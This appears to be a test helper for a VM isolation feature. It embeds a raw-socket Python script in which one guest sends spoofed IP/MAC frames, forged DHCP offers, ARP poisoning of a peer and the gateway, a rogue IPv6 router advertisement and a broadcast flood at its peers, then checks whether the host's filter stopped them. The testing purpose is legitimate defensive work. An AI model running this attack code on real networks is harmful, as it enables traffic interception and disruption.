# The attacks of one machine on its peers on an isolated network (isolation peers), made with raw frames from inside the guest, and what the
# peers heard. Shared by isolate_peers_hostile (filtered peers: they reach nothing) and isolate_peers_hostile_open (open peers: the same
# attacks work, so that the first is known to prove something).
# A scenario that loads this file must say requires("incus") and requires("egress").

load("lib/spec.star", "machine", "shell", "http_server_script")
load("lib/guest.star", "guest_http_get")

TAG = "wei-peers-hostile"

# The listener of the victim: UDP ports 9000, 67 and 68 on every address, and a sniffer for IPv6 router advertisements.
LISTENER = """import socket, struct, threading, time
log = open("/tmp/@@TAG@@.log", "a", buffering=1)
def udp(port):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", port))
    while True:
        d, a = s.recvfrom(2048)
        log.write("udp %s %d %d %s\\n" % (a[0], a[1], port, d[:40].decode("latin1")))
for p in (9000, 67, 68):
    threading.Thread(target=udp, args=(p,), daemon=True).start()
def sniff():
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
    s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 64 * 1024 * 1024)
    s.bind(("eth0", 0))
    while True:
        f = s.recv(2048)
        if len(f) > 54 and f[12:14] == b"\\x86\\xdd" and f[20] == 58 and f[54] == 134:
            log.write("ra %s\\n" % f[6:12].hex())
threading.Thread(target=sniff, daemon=True).start()
while True:
    time.sleep(60)
"""

# What the hostile machine sends. Every frame has the machine's own port to leave by: what the host's filter looks at is the frame.
ATTACKER = """import socket, struct, time
def mac(s): return bytes.fromhex(s.replace(":", ""))
def cs(b):
    t = sum(struct.unpack("!%dH" % (len(b) // 2), b))
    while t >> 16: t = (t & 0xffff) + (t >> 16)
    return (~t) & 0xffff
def udp(smac, dmac, sip, dip, sport, dport, data):
    u = struct.pack("!HHHH", sport, dport, 8 + len(data), 0) + data
    h = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(u), 0, 0, 64, 17, 0, socket.inet_aton(sip), socket.inet_aton(dip))
    h = h[:10] + struct.pack("!H", cs(h)) + h[12:]
    return mac(dmac) + mac(smac) + b"\\x08\\x00" + h + u
def arp(smac, dmac, sha, spa, tpa):
    return mac(dmac) + mac(smac) + b"\\x08\\x06" + struct.pack("!HHBBH", 1, 0x0800, 6, 4, 1) + mac(sha) + socket.inet_aton(spa) + bytes(6) + socket.inet_aton(tpa)
def ra(smac):
    icmp = bytes([134, 0, 0, 0, 64, 0, 7, 8]) + bytes(8)
    ip6 = struct.pack("!IHBB", 0x60000000, len(icmp), 58, 255) + bytes.fromhex("fe800000000000000000000000000001") + bytes.fromhex("ff020000000000000000000000000001")
    return mac("33:33:00:00:00:01") + mac(smac) + b"\\x86\\xdd" + ip6 + icmp
A_MAC, B_MAC, C_MAC = "@@A_MAC@@", "@@B_MAC@@", "@@C_MAC@@"
A_IP, B_IP, C_IP, GW = "@@A_IP@@", "@@B_IP@@", "@@C_IP@@", "@@GW@@"
BC = "ff:ff:ff:ff:ff:ff"
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
s.bind(("eth0", 0))
frames = [
    udp(A_MAC, C_MAC, A_IP, C_IP, 40000, 9000, b"T:own"),
    udp(A_MAC, C_MAC, B_IP, C_IP, 40001, 9000, b"T:ip-spoof"),
    udp(B_MAC, C_MAC, A_IP, C_IP, 40002, 9000, b"T:mac-spoof"),
    udp(B_MAC, C_MAC, B_IP, C_IP, 40003, 9000, b"T:both-spoof"),
    udp(A_MAC, C_MAC, A_IP, C_IP, 67, 68, b"T:dhcp-offer"),
    udp(A_MAC, BC, A_IP, "255.255.255.255", 67, 68, b"T:dhcp-offer-bc"),
    udp(A_MAC, BC, "0.0.0.0", "255.255.255.255", 68, 67, b"T:dhcp-discover"),
    udp(A_MAC, BC, "0.0.0.0", "255.255.255.255", 40004, 9000, b"T:zero-ip"),
    arp(A_MAC, C_MAC, A_MAC, B_IP, C_IP),
    arp(A_MAC, C_MAC, A_MAC, GW, C_IP),
    ra(A_MAC),
]
for i in range(3):
    for f in frames:
        s.send(f)
        time.sleep(0.01)
time.sleep(1)
f = udp(A_MAC, BC, A_IP, "255.255.255.255", 40005, 7777, bytes(8))
for i in range(6000):
    s.send(f)
"""

def fill(tmpl, **kw):
    s = tmpl.replace("@@TAG@@", TAG)
    for k, v in kw.items():
        s = s.replace("@@" + k + "@@", v)
    return s

def peers_env(level = None):
    """Three machines: a (the hostile one), b and c (the peers), on one isolated network with no way out. level is peer_network."""
    eg = {"isolation": "peers", "via": "none"}
    if level != None:
        eg["peer_network"] = level
    return env_put([
        machine("a", egress = eg),
        machine("b", egress = eg, provisioners = [shell("serve", http_server_script(8080, "hello-from-b"))]),
        machine("c", egress = eg, provisioners = [shell("serve", http_server_script(8081, "hello-from-c"))]),
    ])

def card(e, name):
    """What the daemon recorded for a machine, and its card: the address, the MAC, the host's name of the port and the bridge."""
    inst = incus_query("/1.0/instances/" + instance(e, name))
    rec = json.decode(inst["config"]["user.wei.egress"])
    dev = inst["devices"]["provision-iso0"]
    port = dev.get("host_name", "")
    st = incus_query("/1.0/instances/" + instance(e, name) + "/state")
    nets = st.get("network") or {}
    host_if = [v.get("host_name", "") for k, v in nets.items() if k != "lo" and v.get("host_name", "") != ""]
    assert_eq(len(host_if), 1, "the host's end of %s's card: %s" % (name, str(nets)))
    return {"address": rec["address"], "bridge": rec["bridge"], "mac": dev["hwaddr"], "port": port, "level": rec.get("peer_network", ""), "port_name": host_if[0]}

def put_script(e, name, path, body):
    guest_exec(e, name, "cat > %s <<'WEI_EOF'\n%s\nWEI_EOF" % (path, body))

def attack(e):
    """Runs the whole attack of a on c and b, and returns what c heard: the log of its listener."""
    a, b, c = card(e, "a"), card(e, "b"), card(e, "c")
    gw = c["address"].rsplit(".", 1)[0] + ".1"
    guest_exec(e, "c", "rm -f /tmp/%s.log; pkill -f '[w]ei-peers-hostile-l[.]py'; true" % TAG)
    put_script(e, "c", "/tmp/%s-l.py" % TAG, fill(LISTENER))
    guest_exec(e, "c", "setsid nohup python3 /tmp/%s-l.py >/tmp/%s-l.out 2>&1 < /dev/null & sleep 1; pgrep -f '[w]ei-peers-hostile-l[.]py' >/dev/null" % (TAG, TAG))
    # Five seconds after b has last used its entry for c (delay_first_probe_time), b's kernel asks c again, with a request that carries b's own MAC address, and c
    # puts that in its table: a forged entry is put right by itself within seconds, and the attack takes about as long. The same holds for c's own entries. What
    # is checked below is what the attack did, not how long it lasts, so both machines are told not to ask for a good while.
    for n in ["b", "c"]:
        guest_exec(e, n, "sysctl -w net.ipv4.neigh.eth0.delay_first_probe_time=300 net.ipv4.neigh.eth0.base_reachable_time_ms=300000 >/dev/null")
    # c has talked to b and to the gateway, as a machine does: it has the real neighbours that the attack tries to replace.
    guest_exec(e, "c", "ping -c1 -W1 %s >/dev/null 2>&1; ping -c1 -W1 %s >/dev/null 2>&1; true" % (b["address"], gw))
    real_b = guest_exec(e, "c", "ip neigh show %s | awk '{for(i=1;i<NF;i++) if($i==\"lladdr\") print $(i+1)}'" % b["address"])["output"].strip()
    real_gw = guest_exec(e, "c", "ip neigh show %s | awk '{for(i=1;i<NF;i++) if($i==\"lladdr\") print $(i+1)}'" % gw)["output"].strip()
    assert_eq(real_b, b["mac"], "c knows the real b")
    assert_true(real_gw != "" and real_gw != a["mac"], "c knows the host's gateway: " + real_gw)
    # The kernel ignores a new MAC address for an entry that was confirmed less than a second ago (arp_locktime, one second): the first ping
    # above and the attack's three short rounds must not fall inside it, or an open network shows an entry that was never replaced.
    sleep(2)
    put_script(e, "a", "/tmp/%s-a.py" % TAG, fill(ATTACKER, A_MAC = a["mac"], B_MAC = b["mac"], C_MAC = c["mac"], A_IP = a["address"], B_IP = b["address"], C_IP = c["address"], GW = gw))
    # The broadcasts are counted on the host, at the port of c: what the guest's own receiver keeps is not what the filter let through.
    tx0 = int(sh("cat /sys/class/net/%s/statistics/tx_packets" % c["port_name"])["output"].strip())
    guest_exec(e, "a", "python3 /tmp/%s-a.py" % TAG, timeout = 300)
    sleep(2)
    tx1 = int(sh("cat /sys/class/net/%s/statistics/tx_packets" % c["port_name"])["output"].strip())
    return {
        "log": guest_exec(e, "c", "cat /tmp/%s.log" % TAG)["output"],
        "b_seen_by_c": guest_exec(e, "c", "ip neigh show %s | awk '{for(i=1;i<NF;i++) if($i==\"lladdr\") print $(i+1)}'" % b["address"])["output"].strip(),
        "gw_seen_by_c": guest_exec(e, "c", "ip neigh show %s | awk '{for(i=1;i<NF;i++) if($i==\"lladdr\") print $(i+1)}'" % gw)["output"].strip(),
        "a": a, "b": b, "real_gw": real_gw, "frames_to_c": tx1 - tx0,
    }

def check_attack(got, filtered):
    """filtered: the frames that are not a's own are dropped on the host, and everything else a does is as before. Otherwise they all arrive."""
    log = got["log"]
    # What a machine may send, it can, either way: its own address from its own MAC, and a DHCP client's first message.
    assert_contains(log, "T:own", "a frame of its own is heard")
    assert_contains(log, "T:dhcp-discover", "a DHCP client's DISCOVER is let through")
    for tag in ["T:ip-spoof", "T:mac-spoof", "T:both-spoof", "T:dhcp-offer", "T:dhcp-offer-bc", "T:zero-ip"]:
        if filtered:
            assert_true(tag not in log, tag + " reached c:\n" + log[:600])
        else:
            assert_contains(log, tag, "the attack is a real one: " + tag)
    if filtered:
        assert_true("ra " not in log, "a router advertisement of a reached c")
        assert_eq(got["b_seen_by_c"], got["b"]["mac"], "c still has b's real MAC")
        assert_eq(got["gw_seen_by_c"], got["real_gw"], "c still has the real gateway")
        n = got["frames_to_c"]
        assert_true(n > 0 and n < 3500, "the broadcasts of a are limited: %d of 6000 reached the port of c" % n)
    else:
        assert_contains(log, "ra " + got["a"]["mac"].replace(":", ""), "the router advertisement arrives")
        assert_eq(got["b_seen_by_c"], got["a"]["mac"], "c now sends b's traffic to a")
        assert_eq(got["gw_seen_by_c"], got["a"]["mac"], "c now sends the gateway's traffic to a")
        n = got["frames_to_c"]
        assert_true(n > 5500, "without the limit the broadcasts arrive: %d of 6000" % n)

def check_services(e, zone_check = True):
    """What peers are for: a reaches b and c by address and by name, and the zone's names resolve, either way."""
    b, c = card(e, "b"), card(e, "c")
    assert_contains(guest_http_get(e, "a", b["address"], 8080), "hello-from-b", "a reaches b by address")
    assert_contains(guest_http_get(e, "a", "c", 8081), "hello-from-c", "a reaches c by name")
    assert_contains(guest_http_get(e, "c", "b", 8080), "hello-from-b", "c reaches b by name")
    assert_contains(guest_http_get(e, "b", "c", 8081), "hello-from-c", "b reaches c by name")
